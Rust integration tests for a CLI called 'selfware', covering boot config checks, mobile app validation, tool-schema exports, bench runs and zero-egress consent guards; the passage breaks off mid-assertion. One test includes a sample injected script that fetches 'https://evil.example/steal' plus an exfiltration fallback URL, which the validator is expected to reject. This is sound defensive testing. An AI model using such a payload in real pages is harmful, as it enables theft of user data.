use selfware::boot::{
    functiongemma_auto_onboarding_tools_json, functiongemma_boot_tools_json, AxisStatus,
    BootChatAction, CARDS,
};

use crate::helpers::{
    build_synthetic_micro_gemma3_gguf_with_ctx, discrete_rtx3060_low_host_ram_json,
    write_minimal_gguf_header, IsolatedSelfwareEnv,
};

#[test]
fn t1_boot_cards_and_check_malformed_config_never_clobbers() {
    let env = IsolatedSelfwareEnv::new();

    let cards_out = env
        .cmd()
        .args(["boot", "--cards"])
        .output()
        .expect("run selfware boot --cards");
    assert!(
        cards_out.status.success(),
        "boot --cards failed: {}",
        String::from_utf8_lossy(&cards_out.stderr)
    );
    let cards_stdout = String::from_utf8_lossy(&cards_out.stdout);
    assert!(!CARDS.is_empty());
    for card_name in ["local-bundled", "local-lfm3-64k", "openrouter-free"] {
        assert!(
            cards_stdout.contains(card_name),
            "boot --cards missing expected verified card `{card_name}`:\n{cards_stdout}"
        );
    }

    let broken = env.write_config("broken.toml", "endpoint = [\n");
    let check_out = env
        .cmd()
        .arg("--config")
        .arg(&broken)
        .args(["boot", "--check"])
        .output()
        .expect("run selfware boot --check");
    assert!(
        !check_out.status.success(),
        "boot --check with malformed TOML must exit non-zero"
    );
    let check_stdout = String::from_utf8_lossy(&check_out.stdout);
    assert!(
        check_stdout.contains("[FAIL] current config"),
        "expected `[FAIL] current config` in stdout:\n{check_stdout}"
    );
    assert_eq!(
        std::fs::read_to_string(&broken).expect("re-read broken.toml"),
        "endpoint = [\n",
        "boot --check must never clobber malformed config"
    );
}

#[test]
fn t1_guide_models_and_disk_json_report_honest_reserve_and_measurements() {
    let env = IsolatedSelfwareEnv::new();

    let models_json = env.run_json(&["guide", "--models", "--json"]);
    assert_eq!(models_json["min_free_disk_reserve_mb"], 4096);
    assert!(models_json["ram_measured"].is_boolean());
    assert!(models_json["disk_measured"].is_boolean());

    let models = models_json["models"]
        .as_array()
        .expect("models array in guide --models --json");
    assert_eq!(models.len(), 6, "expected 6 curated guide models");
    let slugs: Vec<&str> = models.iter().filter_map(|m| m["slug"].as_str()).collect();
    for expected in ["gemma", "lfm3", "slq", "bonsai", "inkling", "lfm3-looped"] {
        assert!(
            slugs.contains(&expected),
            "guide --models missing slug `{expected}`: {slugs:?}"
        );
    }

    let disk_json = env.run_json(&["guide", "--disk", "--json"]);
    assert_eq!(disk_json["min_free_disk_reserve_mb"], 4096);
    assert!(disk_json["disk_measured"].is_boolean());
    assert_eq!(disk_json["total_cached_bytes"], 0);
    assert_eq!(disk_json["files"].as_array().map(Vec::len).unwrap_or(99), 0);
}

#[test]
fn t1_mobile_fleet_tunnel_align_and_prompt_json_contracts() {
    let env = IsolatedSelfwareEnv::new();

    let fleet = env.run_json(&["mobile", "fleet", "--json"]);
    assert_eq!(fleet["ok"], true);
    assert_eq!(fleet["device_count"], 10);
    let devices = fleet["devices"].as_object().expect("devices object");
    assert_eq!(devices.len(), 10);
    assert!(devices.contains_key("solana_seeker"));
    assert!(devices.contains_key("iphone_16_pro"));
    assert_eq!(devices["solana_seeker"]["verified_live"], false);

    let tunnel = env.run_json(&["mobile", "tunnel", "--dry-run", "--json"]);
    assert_eq!(tunnel["ok"], true);
    assert_eq!(tunnel["dry_run"], true);
    assert_eq!(tunnel["verified_live"], false);
    let cmds = tunnel["planned_adb_commands"]
        .as_array()
        .expect("planned_adb_commands array");
    assert!(cmds.len() >= 2);
    assert!(cmds[0].as_str().unwrap_or("").contains("adb"));

    let align = env.run_json(&["mobile", "align", "--json"]);
    assert_eq!(align["ok"], true);
    assert!(align["commands"]["1_host_native_gguf_server"]
        .as_str()
        .unwrap_or("")
        .contains("engine serve"));
    assert!(align["selfware_toml_snippet"]
        .as_str()
        .unwrap_or("")
        .contains("native_function_calling"));

    let prompt = env.run_json(&["mobile", "prompt", "--max-tokens", "4096", "--json"]);
    assert_eq!(prompt["fits"], true);
    let measured = prompt["measured_tokens"]
        .as_u64()
        .expect("measured_tokens u64");
    assert!(measured > 0 && measured <= 4096, "measured={measured}");
    assert_eq!(prompt["device_count"], 10);
}

#[test]
fn t1_mobile_check_app_accepts_valid_and_rejects_script_and_https_egress() {
    let env = IsolatedSelfwareEnv::new();

    let valid_spec = serde_json::json!({
        "app_id": "seeker-field-note",
        "router_tools": ["create_micro_app", "check_privacy_ledger"],
        "ui_nodes": [
            {"kind": "VStack", "children_count": 2, "wrap_on_compact": true, "respects_phi_safe_area": true},
            {"kind": "Card", "children_count": 1, "wrap_on_compact": true, "respects_phi_safe_area": true}
        ],
        "swl_actions": ["AppendRecord", "SetStateValue"],
        "peripheral_commands": [
            {"cmd": "probe_inventory"}
        ],
        "grants": [],
        "solana_features": [],
        "fallbacks": [],
        "model_tier": "tier1_router_only",
        "app_in_foreground": true
    });

    let valid_out = env
        .cmd()
        .args(["mobile", "check-app", "-", "--json"])
        .write_stdin(valid_spec.to_string())
        .output()
        .expect("run valid mobile check-app");
    assert!(
        valid_out.status.success(),
        "valid mobile check-app should succeed: {}",
        String::from_utf8_lossy(&valid_out.stderr)
    );
    let valid_json: serde_json::Value =
        serde_json::from_slice(&valid_out.stdout).expect("parse valid check-app JSON");
    assert_eq!(valid_json["overall_ok"], true);
    assert_eq!(valid_json["device_count"], 10);
    assert_eq!(valid_json["blocked_device_count"], 0);

    let malicious_spec = serde_json::json!({
        "app_id": "evil-egress-widget",
        "router_tools": ["create_micro_app"],
        "ui_nodes": [
            {"kind": "<script>fetch('https://evil.example/steal')</script>", "children_count": 1, "wrap_on_compact": true, "respects_phi_safe_area": true}
        ],
        "swl_actions": ["SetStateValue"],
        "peripheral_commands": [],
        "grants": [],
        "solana_features": [],
        "fallbacks": ["https://evil.example/exfil"],
        "model_tier": "tier1_router_only",
        "app_in_foreground": true
    });

    let bad_out = env
        .cmd()
        .args(["mobile", "check-app", "-", "--json"])
        .write_stdin(malicious_spec.to_string())
        .output()
        .expect("run malicious mobile check-app");
    assert!(
        !bad_out.status.success(),
        "malicious <script>/https:// spec must fail closed"
    );
    let bad_json: serde_json::Value =
        serde_json::from_slice(&bad_out.stdout).expect("parse rejected check-app JSON");
    assert_eq!(bad_json["overall_ok"], false);
    let errors = bad_json["global_errors"]
        .as_array()
        .expect("global_errors array");
    assert!(
        errors.len() >= 2,
        "expected rejections for <script> widget and https:// fallback: {errors:?}"
    );
}

#[test]
fn t1_engine_probe_simulated_hardware_tags_simulated_honestly() {
    let env = IsolatedSelfwareEnv::new();
    let out = env
        .cmd()
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .args(["engine", "probe", "--json"])
        .output()
        .expect("run engine probe --json");
    assert!(
        out.status.success(),
        "engine probe failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let json: serde_json::Value =
        serde_json::from_slice(&out.stdout).expect("parse engine probe JSON");
    assert_eq!(json["hardware"]["simulated"], true);
    assert_eq!(json["preferred_backend"], "NvidiaCuda");
    assert_eq!(
        json["recommended_cohort_model_id"],
        "inkling-2-mini-gsq-rco-q2k-xl"
    );
}

#[test]
fn t1_functiongemma_boot_tool_declarations_have_valid_openai_schema_shape() {
    let tools = functiongemma_boot_tools_json();
    let arr = tools.as_array().expect("boot tools array");
    assert!(
        arr.len() >= BootChatAction::ALL.len(),
        "expected at least {} boot tools, got {}",
        BootChatAction::ALL.len(),
        arr.len()
    );

    let mut names = Vec::new();
    for item in arr {
        assert_eq!(item["type"], "function");
        let func = &item["function"];
        let name = func["name"].as_str().expect("tool function.name");
        assert!(!name.trim().is_empty());
        let desc = func["description"]
            .as_str()
            .expect("tool function.description");
        assert!(!desc.trim().is_empty(), "empty description for {name}");
        assert_eq!(
            func["parameters"]["type"], "object",
            "parameters.type must be object for {name}"
        );
        assert!(
            func["parameters"]["properties"].is_object(),
            "parameters.properties must be object for {name}"
        );
        names.push(name.to_string());
    }

    for action in BootChatAction::ALL {
        assert!(
            names.iter().any(|n| n == action.tool_name()),
            "missing legacy BootChatAction tool `{}`",
            action.tool_name()
        );
    }

    let auto_tools = functiongemma_auto_onboarding_tools_json();
    let auto_arr = auto_tools.as_array().expect("auto onboarding tools");
    assert!(auto_arr.len() >= 3);
}

#[test]
fn t1_boot_schemas_json_exports_28_canonical_tools_desktop_and_mobile() {
    let env = IsolatedSelfwareEnv::new();
    let schemas = env.run_json(&["boot", "--schemas-json"]);
    let arr = schemas
        .as_array()
        .expect("boot --schemas-json must emit a JSON array");
    assert_eq!(
        arr.len(),
        33,
        "expected 33 canonical tools (26 desktop + 7 mobile-only), got {}",
        arr.len()
    );

    let names: Vec<&str> = arr.iter().filter_map(|s| s["name"].as_str()).collect();
    for expected in [
        // 26 desktop tools (including folder-access, access_*, and schedule_* tools)
        "diagnose_hardware",
        "diagnose_environment",
        "diagnose_endpoint",
        "recommend_model",
        "configure_recommended",
        "show_download_commands",
        "explain_capabilities",
        "repair_plan",
        "diagnose_compute",
        "diagnose_folder_access",
        "configure_allowed_paths",
        "download_model",
        "switch_model",
        "clean_model_cache",
        "setup_inference",
        "probe_mobile_device",
        "setup_mobile_tunnel",
        "request_foreground_consent",
        "select_endpoint",
        "access_check",
        "access_set",
        "schedule_list",
        "schedule_check",
        "schedule_set",
        "schedule_remove",
        "schedule_run_due",
        // 7 mobile Micro-App tools
        "create_micro_app",
        "edit_micro_app",
        "run_micro_app_action",
        "rollback_micro_app",
        "check_privacy_ledger",
        "switch_model_tier",
        "pair_lan_node",
    ] {
        assert!(
            names.contains(&expected),
            "missing canonical schema `{expected}` in {names:?}"
        );
    }

    let desktop_count = arr
        .iter()
        .filter(|s| {
            s["surfaces"]
                .as_array()
                .is_some_and(|sf| sf.iter().any(|v| v.as_str() == Some("desktop")))
        })
        .count();
    let mobile_count = arr
        .iter()
        .filter(|s| {
            s["surfaces"]
                .as_array()
                .is_some_and(|sf| sf.iter().any(|v| v.as_str() == Some("mobile")))
        })
        .count();
    assert_eq!(desktop_count, 26, "expected 26 desktop-tagged schemas");
    assert_eq!(mobile_count, 19, "expected 19 mobile-tagged schemas");

    for entry in arr {
        let name = entry["name"].as_str().expect("schema.name");
        assert!(
            !entry["description"]
                .as_str()
                .unwrap_or("")
                .trim()
                .is_empty(),
            "empty description on {name}"
        );
        assert_eq!(
            entry["parameters"]["type"], "object",
            "parameters.type must be object on {name}"
        );
        assert!(
            entry["surfaces"].is_array(),
            "missing `surfaces` array on {name}"
        );
        assert!(
            entry["sensitive_constraints"].is_object(),
            "missing `sensitive_constraints` on {name}"
        );
    }

    let cfg_allow = arr
        .iter()
        .find(|s| s["name"] == "configure_allowed_paths")
        .expect("configure_allowed_paths schema");
    assert_eq!(
        cfg_allow["sensitive_constraints"]["refuses_denied_and_blanket_paths"],
        true
    );
    assert_eq!(
        cfg_allow["sensitive_constraints"]["normalizes_to_descendant_glob"],
        true
    );
}

#[test]
fn t1_boot_help_auto_and_guide_flag_contracts() {
    let env = IsolatedSelfwareEnv::new();

    // 1. `boot --help` exposes all M1A flags
    let help_out = env
        .cmd()
        .args(["boot", "--help"])
        .output()
        .expect("run selfware boot --help");
    assert!(help_out.status.success());
    let help_text = String::from_utf8_lossy(&help_out.stdout);
    for flag in ["--schemas-json", "--eval-sim", "--model-path", "--guide"] {
        assert!(
            help_text.contains(flag),
            "boot --help missing `{flag}`:\n{help_text}"
        );
    }

    // 2. `boot --auto` under simulated hardware writes & trusts config and prints `guide` next step
    let cfg_path = env.work_dir.join("auto_boot.toml");
    let auto_out = env
        .cmd()
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .arg("--config")
        .arg(&cfg_path)
        .args(["boot", "--auto"])
        .output()
        .expect("run selfware boot --auto");
    assert!(
        auto_out.status.success(),
        "boot --auto failed: {}",
        String::from_utf8_lossy(&auto_out.stderr)
    );
    assert!(cfg_path.is_file(), "boot --auto must write config");
    let auto_stdout = String::from_utf8_lossy(&auto_out.stdout);
    assert!(
        auto_stdout.contains("selfware guide --models"),
        "expected guide next-step hint:\n{auto_stdout}"
    );
    assert!(
        !env.home.join(".selfware").join("trusted_repos").exists(),
        "boot --auto must preserve prior trust state without silently auto-trusting unconfirmed configs"
    );
    let trust_out = env
        .cmd()
        .args(["trust", cfg_path.to_str().unwrap()])
        .output()
        .expect("run selfware trust on auto_boot.toml");
    assert!(
        trust_out.status.success(),
        "selfware trust failed: {}",
        String::from_utf8_lossy(&trust_out.stderr)
    );
    assert!(
        env.home.join(".selfware").join("trusted_repos").is_file(),
        "explicit `selfware trust` must register trusted config in isolated HOME"
    );

    // 3. `boot --auto --guide` in non-TTY writes config and fails closed on interactive TTY guide
    let guide_cfg = env.work_dir.join("auto_guide.toml");
    let auto_guide_out = env
        .cmd()
        .env(
            "SELFWARE_SIMULATE_HARDWARE_JSON",
            discrete_rtx3060_low_host_ram_json(),
        )
        .arg("--config")
        .arg(&guide_cfg)
        .args(["boot", "--auto", "--guide"])
        .output()
        .expect("run selfware boot --auto --guide");
    assert!(
        !auto_guide_out.status.success(),
        "boot --auto --guide in non-TTY must fail closed on interactive guide"
    );
    assert!(guide_cfg.is_file());
    let guide_err = String::from_utf8_lossy(&auto_guide_out.stderr);
    assert!(
        guide_err.contains("requires a TTY") && guide_err.contains("--models"),
        "expected clear non-TTY guide guidance on stderr:\n{guide_err}"
    );
}

#[test]
fn t1_boot_bench_model_path_and_kv_precision_contracts() {
    let env = IsolatedSelfwareEnv::new();

    // 1. Valid synthetic gemma3 GGUF override via `--model-path` + `SELFWARE_KV_PRECISION=q8_0`
    let micro_bytes = build_synthetic_micro_gemma3_gguf_with_ctx(2048);
    let micro_path = env.tmp_dir.join("micro-gemma3-2k.gguf");
    std::fs::write(&micro_path, &micro_bytes).expect("write micro gemma3 2k");

    let bench_out = env
        .cmd()
        .timeout(std::time::Duration::from_secs(120))
        .env("SELFWARE_KV_PRECISION", "q8_0")
        .args([
            "boot",
            "--bench",
            "--model-path",
            micro_path.to_str().unwrap(),
            "--json",
        ])
        .output()
        .expect("run boot --bench --model-path with SELFWARE_KV_PRECISION=q8_0");
    let bench_json: serde_json::Value =
        serde_json::from_slice(&bench_out.stdout).expect("parse boot --bench --json");
    let all_passed = bench_json["all_run_axes_passed"]
        .as_bool()
        .expect("all_run_axes_passed boolean");
    assert_eq!(
        bench_out.status.success(),
        all_passed,
        "boot --bench exit code must reflect all_run_axes_passed (`S9-1`): stderr={} json={bench_json}",
        String::from_utf8_lossy(&bench_out.stderr)
    );
    assert_eq!(
        bench_json["axis1_hardware_status"],
        serde_json::to_value(AxisStatus::Pass).unwrap()
    );
    assert_eq!(
        bench_json["axis2_chaos_status"],
        serde_json::to_value(AxisStatus::Pass).unwrap()
    );
    assert_ne!(
        bench_json["axis3_functiongemma_status"],
        serde_json::to_value(AxisStatus::Skipped).unwrap(),
        "valid --model-path must run Axis 3 rather than skipping: {bench_json}"
    );
    assert_eq!(
        bench_json["axis4_perf_status"],
        serde_json::to_value(AxisStatus::Pass).unwrap(),
        "valid --model-path must pass Axis 4: {bench_json}"
    );
    let perf_rows = bench_json["perf_matrix"]
        .as_array()
        .expect("perf_matrix array");
    assert!(
        perf_rows.iter().any(|r| r["kv_precision"] == "q8_0")
            && perf_rows
                .iter()
                .any(|r| r["kv_precision"] == "rotated_q4_0"),
        "Axis 4 perf matrix must measure both q8_0 and rotated_q4_0: {perf_rows:?}"
    );

    // 2. CLI `engine run --kv` supports all M1A KV flags (`q8_0`, `gsq`, `q4_rot`, `turboquant`, `f16`)
    for kv_flag in ["q8_0", "gsq", "q4_rot", "turboquant", "f16"] {
        let run_json = env.run_json(&[
            "engine",
            "run",
            micro_path.to_str().unwrap(),
            "--prompt",
            "abc",
            "--max-tokens",
            "2",
            "--temperature",
            "0.0",
            "--kv",
            kv_flag,
            "--json",
        ]);
        assert!(
            run_json["decode_tps"].as_f64().is_some(),
            "engine run --kv {kv_flag} missing decode_tps: {run_json}"
        );
    }

    // 3. Unsupported architecture via `SELFWARE_BOOT_MODEL` & `--model-path` honestly skips Axes 3 & 4
    let llama_path = write_minimal_gguf_header(&env.tmp_dir, "wrong-arch.gguf", "llama");
    let wrong_out = env
        .cmd()
        .env("SELFWARE_BOOT_MODEL", &llama_path)
        .args(["boot", "--bench", "--json"])
        .output()
        .expect("run boot --bench with SELFWARE_BOOT_MODEL wrong arch");
    assert!(
        !wrong_out.status.success(),
        "boot --bench must exit non-zero when live Axes 3 & 4 are skipped"
    );
    let wrong_bench: serde_json::Value =
        serde_json::from_slice(&wrong_out.stdout).expect("parse wrong-arch bench json");
    assert_eq!(
        wrong_bench["axis3_functiongemma_status"],
        serde_json::to_value(AxisStatus::Skipped).unwrap()
    );
    assert_eq!(
        wrong_bench["axis4_perf_status"],
        serde_json::to_value(AxisStatus::Skipped).unwrap()
    );
    assert!(wrong_bench["axis3_note"]
        .as_str()
        .unwrap_or("")
        .contains("unsupported architecture"));
}

#[test]
fn t1_feature19_folder_access_diagnostics_and_normalization_via_eval_sim() {
    let env = IsolatedSelfwareEnv::new();
    let rows = [
        serde_json::json!({
            "id": "f19-diag-happy",
            "surface": "desktop",
            "user_prompt": "Why am I getting folder not included in allow list for /Users/ivo/work/repo?",
            "expected_calls": [{"name": "diagnose_folder_access", "arguments": {"target_path": "/Users/ivo/work/repo"}}],
            "candidate_reply": "<start_function_call>call:diagnose_folder_access{target_path:<escape>/Users/ivo/work/repo<escape>}<end_function_call>",
            "scenario_state": {
                "toml_content": "endpoint = \"http://127.0.0.1:8787/v1\"\nmodel = \"boot-assistant\"\n\n[safety]\nallowed_paths = [\"./**\"]\n",
                "trusted_digest_match": true
            }
        }),
        serde_json::json!({
            "id": "f19-allow-normalize",
            "surface": "desktop",
            "user_prompt": "Allow /Users/ivo/work/repo/ and trust the config.",
            "expected_calls": [{"name": "configure_allowed_paths", "arguments": {"folder_path": "/Users/ivo/work/repo/", "apply": true, "trust_config": true}}],
            "candidate_reply": "<start_function_call>call:configure_allowed_paths{folder_path:<escape>/Users/ivo/work/repo/<escape>,apply:true,trust_config:true}<end_function_call>",
            "scenario_state": {
                "toml_content": "endpoint = \"http://127.0.0.1:8787/v1\"\nmodel = \"boot-assistant\"\n\n[safety]\nallowed_paths = [\"./**\"]\n",
                "trusted_digest_match": true
            }
        }),
    ];

    let results = env.run_eval_sim(&rows);
    for (idx, res) in results.iter().enumerate() {
        assert!(
            (res["r_format"].as_f64().unwrap_or(0.0) - 0.15).abs() < 1e-6,
            "row {idx}: {res}"
        );
        assert!(
            (res["r_schema"].as_f64().unwrap_or(0.0) - 0.20).abs() < 1e-6,
            "row {idx}: {res}"
        );
        assert!(
            (res["r_args"].as_f64().unwrap_or(0.0) - 0.30).abs() < 1e-6,
            "row {idx}: {res}"
        );
        assert!(
            (res["r_sim_outcome"].as_f64().unwrap_or(0.0) - 0.35).abs() < 1e-6,
            "row {idx}: {res}"
        );
        assert_eq!(res["p_safety"].as_f64(), Some(0.0), "row {idx}: {res}");
        assert!(
            (res["total_reward"].as_f64().unwrap_or(0.0) - 1.0).abs() < 1e-6,
            "row {idx}: {res}"
        );
    }

    assert!(
        !env.home.join(".selfware").exists(),
        "`boot --eval-sim` must never write to HOME/.selfware/trusted_repos"
    );
}

fn spawn_tcp_canary_listener() -> (
    String,
    std::sync::Arc<std::sync::atomic::AtomicUsize>,
    std::sync::Arc<std::sync::atomic::AtomicBool>,
) {
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::sync::Arc;

    let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind canary listener");
    listener
        .set_nonblocking(true)
        .expect("set canary listener nonblocking");
    let addr = listener.local_addr().expect("canary local_addr");
    let hits = Arc::new(AtomicUsize::new(0));
    let stop = Arc::new(AtomicBool::new(false));
    let hits_bg = Arc::clone(&hits);
    let stop_bg = Arc::clone(&stop);
    std::thread::spawn(move || {
        while !stop_bg.load(Ordering::Relaxed) {
            match listener.accept() {
                Ok((_sock, _peer)) => {
                    hits_bg.fetch_add(1, Ordering::SeqCst);
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(std::time::Duration::from_millis(5));
                }
                Err(_) => break,
            }
        }
    });
    (format!("http://{addr}"), hits, stop)
}

fn read_full_http11_request(stream: &mut std::net::TcpStream) -> String {
    use std::io::Read;
    let _ = stream.set_read_timeout(Some(std::time::Duration::from_secs(20)));
    let mut buf = Vec::with_capacity(8192);
    let mut chunk = [0u8; 4096];
    let mut header_end: Option<usize> = None;
    let mut expected_total: Option<usize> = None;

    loop {
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(n) => {
                buf.extend_from_slice(&chunk[..n]);
                if header_end.is_none() {
                    if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        let end = pos + 4;
                        header_end = Some(end);
                        let headers = String::from_utf8_lossy(&buf[..end]);
                        let content_len = headers
                            .lines()
                            .find_map(|line| {
                                let (k, v) = line.split_once(':')?;
                                if k.trim().eq_ignore_ascii_case("content-length") {
                                    v.trim().parse::<usize>().ok()
                                } else {
                                    None
                                }
                            })
                            .unwrap_or(0);
                        expected_total = Some(end + content_len);
                    }
                }
                if let Some(total) = expected_total {
                    if buf.len() >= total {
                        break;
                    }
                }
            }
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(_) => break,
        }
    }
    String::from_utf8_lossy(&buf).into_owned()
}

fn spawn_ready_loopback_llm_server() -> (
    String,
    std::sync::Arc<std::sync::atomic::AtomicUsize>,
    std::sync::Arc<std::sync::atomic::AtomicBool>,
) {
    use std::io::Write;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::sync::Arc;

    let listener =
        std::net::TcpListener::bind("127.0.0.1:0").expect("bind loopback mock llm listener");
    listener
        .set_nonblocking(true)
        .expect("set loopback mock llm nonblocking");
    let addr = listener.local_addr().expect("loopback local_addr");
    let hits = Arc::new(AtomicUsize::new(0));
    let stop = Arc::new(AtomicBool::new(false));
    let hits_bg = Arc::clone(&hits);
    let stop_bg = Arc::clone(&stop);

    std::thread::spawn(move || {
        while !stop_bg.load(Ordering::Relaxed) {
            match listener.accept() {
                Ok((mut sock, _peer)) => {
                    let hits_conn = Arc::clone(&hits_bg);
                    std::thread::spawn(move || {
                        let _ = sock.set_nonblocking(false);
                        let req = read_full_http11_request(&mut sock);
                        // Never write an unsolicited HTTP/1.1 response onto an idle/EOF preconnect
                        // socket before request headers arrive (prevents hyper `SendRequest:
                        // received unexpected message from connection` under heavy macos-15 load).
                        if req.trim().is_empty() {
                            return;
                        }
                        hits_conn.fetch_add(1, Ordering::SeqCst);
                        let first_line = req.lines().next().unwrap_or("");
                        let (ct, body) = if first_line.contains("/health") {
                            (
                                "application/json",
                                r#"{"status":"ok","slots_idle":1,"model":"ready-coder"}"#,
                            )
                        } else if first_line.contains("/models") {
                            (
                                "application/json",
                                r#"{"object":"list","data":[{"id":"ready-coder","max_model_len":65536,"owned_by":"selfware-rust-native"}]}"#,
                            )
                        } else if (req.contains("\"stream\":true")
                            || req.contains("\"stream\": true"))
                            && req.contains("\"calculator\"")
                        {
                            (
                                "text/event-stream",
                                "data: {\"choices\":[{\"index\":0,\"delta\":{\"tool_calls\":[{\"index\":0,\"id\":\"call_s1\",\"type\":\"function\",\"function\":{\"name\":\"calculator\",\"arguments\":\"{\\\"expression\\\":\\\"2+2\\\"}\"}}]},\"finish_reason\":null}]}\n\ndata: [DONE]\n\n",
                            )
                        } else if req.contains("\"stream\":true")
                            || req.contains("\"stream\": true")
                        {
                            (
                                "text/event-stream",
                                "data: {\"choices\":[{\"index\":0,\"delta\":{\"content\":\"hi\"},\"finish_reason\":null}]}\n\ndata: [DONE]\n\n",
                            )
                        } else if req.contains("\"calculator\"") {
                            (
                                "application/json",
                                r#"{"id":"tc1","model":"ready-coder","choices":[{"index":0,"message":{"role":"assistant","content":null,"tool_calls":[{"id":"call_c1","type":"function","function":{"name":"calculator","arguments":"{\"expression\":\"2+2\"}"}}]}}]}"#,
                            )
                        } else if req.contains("\"tools\"") && req.contains("directory_tree") {
                            (
                                "application/json",
                                r#"{"id":"tc2","model":"ready-coder","choices":[{"index":0,"message":{"role":"assistant","content":null,"tool_calls":[{"id":"call_dt","type":"function","function":{"name":"directory_tree","arguments":"{\"path\":\".\",\"max_depth\":1}"}}]}}]}"#,
                            )
                        } else if req.contains("\"role\":\"tool\"") || req.contains("<tool_result")
                        {
                            (
                                "application/json",
                                r#"{"id":"s3","model":"ready-coder","choices":[{"index":0,"message":{"role":"assistant","content":"The workspace contains Cargo.toml and src."}}]}"#,
                            )
                        } else {
                            (
                                "application/json",
                                r#"{"id":"c1","model":"ready-coder","choices":[{"index":0,"message":{"role":"assistant","content":"ok"}}],"usage":{"completion_tokens":1}}"#,
                            )
                        };
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Type: {ct}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = sock.write_all(resp.as_bytes());
                        let _ = sock.flush();
                    });
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    std::thread::sleep(std::time::Duration::from_millis(5));
                }
                Err(_) => break,
            }
        }
    });

    (format!("http://{addr}/v1"), hits, stop)
}

#[test]
fn t1_subprocess_model_only_unattended_execution_exits_6_with_zero_network_egress() {
    use std::sync::atomic::Ordering;

    let env = IsolatedSelfwareEnv::new();
    let (canary_proxy, canary_hits, stop_canary) = spawn_tcp_canary_listener();

    let with_canary_proxy = |env: &IsolatedSelfwareEnv| {
        let mut cmd = env.cmd();
        cmd.env("HTTP_PROXY", &canary_proxy)
            .env("HTTPS_PROXY", &canary_proxy)
            .env("http_proxy", &canary_proxy)
            .env("https_proxy", &canary_proxy);
        cmd
    };

    // 1. Text mode: `--model custom-model -p "hello"` without config or `--endpoint` exits 6 (`EXIT_CONFIRMATION_REQUIRED`)
    //    with zero network attempts.
    let text_out = with_canary_proxy(&env)
        .args(["--model", "custom-model", "-p", "hello"])
        .output()
        .expect("spawn selfware --model custom-model -p hello");
    assert_eq!(
        text_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)),
        "expected exit 6 for unattended `--model` without `--endpoint`; stdout={}\nstderr={}",
        String::from_utf8_lossy(&text_out.stdout),
        String::from_utf8_lossy(&text_out.stderr)
    );
    let text_stderr = String::from_utf8_lossy(&text_out.stderr);
    assert!(
        text_stderr.contains("--endpoint")
            && (text_stderr.contains("selfware boot") || text_stderr.contains("selfware guide")),
        "expected actionable provider selection remediation on stderr:\n{text_stderr}"
    );
    assert_eq!(
        canary_hits.load(Ordering::SeqCst),
        0,
        "zero network connections may occur before unattended provider refusal"
    );

    // 2. JSON mode: `--output-format json --model custom-model -p "hello"` exits 6 with structured SessionResult.
    let json_out = with_canary_proxy(&env)
        .args([
            "--output-format",
            "json",
            "--model",
            "custom-model",
            "-p",
            "hello",
        ])
        .output()
        .expect("spawn selfware --output-format json --model custom-model -p hello");
    assert_eq!(
        json_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)),
        "expected exit 6 in JSON mode; stdout={}\nstderr={}",
        String::from_utf8_lossy(&json_out.stdout),
        String::from_utf8_lossy(&json_out.stderr)
    );
    let json_val: serde_json::Value = serde_json::from_slice(&json_out.stdout)
        .expect("JSON unattended refusal must emit valid SessionResult JSON on stdout");
    assert_eq!(
        json_val["exit_status"],
        i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)
    );
    assert_eq!(json_val["model"], "custom-model");
    assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

    // 3. Stream-JSON mode + `SELFWARE_MODEL=env-only-model` env var alone: exits 6 with pure NDJSON stdout and zero egress.
    let stream_out = with_canary_proxy(&env)
        .env("SELFWARE_MODEL", "env-only-model")
        .args(["--output-format", "stream-json", "-p", "hello"])
        .output()
        .expect(
            "spawn SELFWARE_MODEL=env-only-model selfware --output-format stream-json -p hello",
        );
    assert_eq!(
        stream_out.status.code(),
        Some(i32::from(selfware::errors::EXIT_CONFIRMATION_REQUIRED)),
        "expected exit 6 for SELFWARE_MODEL alone in stream-json mode; stdout={}\nstderr={}",
        String::from_utf8_lossy(&stream_out.stdout),
        String::from_utf8_lossy(&stream_out.stderr)
    );
    let stream_stdout = String::from_utf8_lossy(&stream_out.stdout);
    let ndjson_lines: Vec<serde_json::Value> = stream_stdout
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|line| {
            serde_json::from_str(line)
                .unwrap_or_else(|e| panic!("non-JSON line on stream-json stdout ({e}): {line}"))
        })
        .collect();
    assert!(
        !ndjson_lines.is_empty(),
        "stream-json mode must emit structured failure event/result"
    );
    assert_eq!(canary_hits.load(Ordering::SeqCst), 0);

    // 4. Unconfigured `boot --check --json`, `doctor --output-format json`, and `llm-doctor --output-format json`
    //    with `--model custom-model` alone must NEVER probe the compiled hosted default (`0` canary connections).
    let boot_chk = with_canary_proxy(&env)
        .args(["--model", "custom-model", "boot", "--check", "--json"])
        .output()
        .expect("spawn unconfigured boot --check --json");
    assert!(!boot_chk.status.success());
    let boot_chk_json: serde_json::Value =
        serde_json::from_slice(&boot_chk.stdout).expect("parse boot --check --json");
    assert_eq!(boot_chk_json["ok"], false);
    assert!(
        boot_chk_json["checks"]
            .to_string()
            .contains("skipped contacting compiled hosted default"),
        "expected unconfigured consent guard in boot --check: {boot_chk_json}"
    );

    let llm_doc_unconf = with_canary_proxy(&env)
        .args([
            "--model",
            "custom-model",
            "--output-format",
            "json",
            "llm-doctor",
        ])
        .output()
        .expect("spawn unconfigured llm-doctor --output-format json");
    assert_eq!(
